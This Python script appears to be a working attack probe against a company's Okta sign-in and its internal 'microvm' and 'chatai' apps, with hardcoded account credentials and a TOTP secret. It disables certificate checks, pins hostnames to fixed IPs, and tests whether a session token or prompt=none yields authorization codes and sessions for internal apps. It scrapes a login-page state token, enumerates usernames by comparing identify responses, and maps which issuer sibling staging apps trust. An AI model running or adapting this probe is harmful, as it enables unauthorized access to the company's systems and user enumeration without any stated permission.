#!/usr/bin/env python3
# DECIDE-6: (1) authorize prompt=none w/ and w/o ST -> full Location/query (code? error?)
# (2) modelDataBag stateToken -> /idp/idx/introspect -> remediation names (redirect-idp? enroll-profile? identify?)
# (3) sibling apps chatai / microvm-stg: which issuer do they trust?
import json, time, base64, hmac, hashlib, struct, socket, ssl, urllib.parse, re
from http.client import HTTPSConnection
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
EMAIL = "alexchen356318@maildrop.cc"; PW = "Nq7-Tv2x-Lp9"; SECRET = "SBBTA7INCV3YYME7"; FID = "uftycjpm4p3n5caMT5d7"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(["http/1.1"])
ipmap = {"microvm.circle.com": "3.212.0.93", "chatai.circle.com": "3.212.0.93",
         "microvm-stg.circle.com": "44.217.108.0", "chatai-stg.circle.com": "44.217.108.0"}
_real = socket.getaddrinfo
socket.getaddrinfo = lambda h, p, *a, **k: _real(ipmap.get(h, h), p, *a, **k)
jar = {}
def ckh(h): return "; ".join("%s=%s" % kv for kv in jar.get(h, {}).items())
def take(h, hs):
    for k, v in hs:
        if k.lower() != "set-cookie": continue
        f = v.split(";")[0]
        if "=" in f:
            n, val = f.split("=", 1); jar.setdefault(h, {})[n.strip()] = val.strip()
def http(h, m, p, body=None, ct=None, extra=None, limit=400000, retries=2):
    last = ""
    for _ in range(retries):
        c = HTTPSConnection(h, 443, timeout=25, context=ctx)
        hd = {"Host": h, "User-Agent": UA, "Accept": "*/*"}
        ck = ckh(h)
        if ck: hd["Cookie"] = ck
        if ct: hd["Content-Type"] = ct
        if extra: hd.update(extra)
        try:
            c.request(m, p, body=body, headers=hd)
            r = c.getresponse(); d = r.read(limit); hs = r.getheaders(); c.close(); take(h, hs)
            return r.status, {k.lower(): v for k, v in hs}, d
        except Exception as e:
            try: c.close()
            except Exception: pass
            last = type(e).__name__; time.sleep(1)
    return None, {"err": last}, b""
def totp(s):
    k = base64.b32decode(s.upper() + "=" * ((8 - len(s) % 8) % 8))
    d = hmac.new(k, struct.pack(">Q", int(time.time()) // 30), hashlib.sha1).digest(); o = d[-1] & 0xf
    return "%06d" % ((struct.unpack(">I", d[o:o+4])[0] & 0x7fffffff) % 1000000)

def authurl(host):
    jar.pop(host, None)
    st, hd, d = http(host, "GET", "/api/auth/csrf")
    try: csrf = json.loads(d)["csrfToken"]
    except Exception: return None
    st, hd, d = http(host, "POST", "/api/auth/signin/okta",
                     urllib.parse.urlencode({"csrfToken": csrf, "callbackUrl": "https://%s/" % host, "json": "true"}).encode(),
                     "application/x-www-form-urlencoded", {"Accept": "application/json"})
    au = hd.get("location", "")
    if not au:
        try: au = json.loads(d).get("url", "")
        except Exception: au = ""
    return au

print("PUBIP", http("ifconfig.me", "GET", "/ip", limit=64)[2].decode().strip(), flush=True)
# --- our okta session at login.circle.com
ST = None
st, hd, d = http("login.circle.com", "POST", "/api/v1/authn", json.dumps({"username": EMAIL, "password": PW}).encode(),
                 "application/json", {"Accept": "application/json"})
j = json.loads(d); ST = j.get("sessionToken")
if not ST and j.get("status") == "MFA_REQUIRED":
    st, hd, d = http("login.circle.com", "POST", "/api/v1/authn/factors/%s/verify" % FID,
                     json.dumps({"stateToken": j["stateToken"], "passCode": totp(SECRET)}).encode(),
                     "application/json", {"Accept": "application/json"})
    ST = json.loads(d).get("sessionToken")
print("ST_login", bool(ST), flush=True)

# --- 1. microvm authorize, full location, 4 variants
au = authurl("microvm.circle.com")
p = urllib.parse.urlparse(au); prm = {k: v[0] for k, v in urllib.parse.parse_qs(p.query, keep_blank_values=True).items()}
print("MICROVM_AUTHZ_HOST", p.hostname, "client", prm.get("client_id"), "redirect", prm.get("redirect_uri"), flush=True)
ipmap.setdefault(p.hostname, p.hostname)
for lbl, mods in [("plain", {}), ("prompt_none", {"prompt": "none"}), ("st", {"sessionToken": ST}),
                  ("st_prompt_none", {"sessionToken": ST, "prompt": "none"})]:
    pp = dict(prm); pp.update(mods)
    st, hd, d = http(p.hostname, "GET", p.path + "?" + urllib.parse.urlencode(pp), extra={"Accept": "text/html"})
    loc = hd.get("location", "")
    print("AUTHZ %-14s -> %s len=%d LOC=%s" % (lbl, st, len(d), loc), flush=True)
    if loc:
        qq = urllib.parse.parse_qs(urllib.parse.urlparse(loc).query)
        print("     q:", {k: v[0][:60] for k, v in qq.items() if k in ("code", "error", "error_description", "state")}, flush=True)
        if qq.get("code"):
            cp = urllib.parse.urlparse(loc)
            st2, hd2, d2 = http("microvm.circle.com", "GET", cp.path + "?" + cp.query, extra={"Accept": "text/html"})
            print("     CALLBACK -> %s loc=%s" % (st2, hd2.get("location", "")), flush=True)
            st3, hd3, d3 = http("microvm.circle.com", "GET", "/api/auth/session", extra={"Accept": "application/json"})
            print("     SESSION -> %s %s" % (st3, d3[:500]), flush=True)
            break

# --- 2. modelDataBag from the login page of circlefin -> introspect
st, hd, d = http("circlefin.okta.com", "GET", "/signin/default", extra={"Accept": "text/html"})
html = d.decode("utf-8", "replace")
bag = {}
m = re.search(r"var modelDataBag = '(.+?)';", html, re.S)
if m:
    try: bag = json.loads(m.group(1).encode().decode("unicode_escape"))
    except Exception as e: print("BAG_PARSE_ERR", e, flush=True)
print("BAG_KEYS", sorted(bag.keys()), flush=True)
stt = bag.get("stateToken", "")
if stt:
    st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/introspect", json.dumps({"stateToken": stt}).encode(),
                     "application/json", {"Accept": "application/json"})
    try: jj = json.loads(d)
    except Exception: jj = {}
    rem = (jj.get("remediation") or {}).get("value", []) if isinstance(jj.get("remediation"), dict) else []
    print("INTROSPECT", st, "rem:", [(r.get("name"), list((r.get("relatesTo") or [{}])[0].keys())) for r in rem], flush=True)
    print("  user:", json.dumps(jj.get("user", {}))[:400], flush=True)
    print("  currentAuthenticator:", json.dumps(jj.get("currentAuthenticator", {}))[:300], flush=True)
    print("  messages:", json.dumps((jj.get("messages") or {}).get("value", []))[:300], flush=True)
    # identify (real vs fake) using fresh state each time
    for ident in ["zzz-nobody-951137@example.invalid", EMAIL]:
        st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/introspect", json.dumps({"stateToken": stt}).encode(),
                         "application/json", {"Accept": "application/json"})
        try: sh = json.loads(d).get("stateHandle", "")
        except Exception: sh = ""
        st, hd, d = http("circlefin.okta.com", "POST", "/idp/idx/identify",
                         json.dumps({"stateHandle": sh, "identifier": ident}).encode(), "application/json",
                         {"Accept": "application/json"})
        try: jk = json.loads(d)
        except Exception: jk = {}
        rr = (jk.get("remediation") or {}).get("value", []) if isinstance(jk.get("remediation"), dict) else []
        print("IDENTIFY %-38s -> %s rem=%s msgs=%s" % (ident, st, [r.get("name") for r in rr],
              json.dumps((jk.get("messages") or {}).get("value", []))[:200]), flush=True)

# --- 3. sibling apps' issuer
for host in ["chatai.circle.com", "microvm-stg.circle.com", "chatai-stg.circle.com"]:
    a2 = authurl(host)
    if not a2:
        print("SIB %s -> NO AUTH URL" % host, flush=True); continue
    p2 = urllib.parse.urlparse(a2); q2 = {k: v[0] for k, v in urllib.parse.parse_qs(p2.query).items()}
    print("SIB %s -> issuer=%s client=%s redirect=%s scope=%s" % (host, p2.hostname, q2.get("client_id"),
          q2.get("redirect_uri"), q2.get("scope")), flush=True)
print("DONE", flush=True)
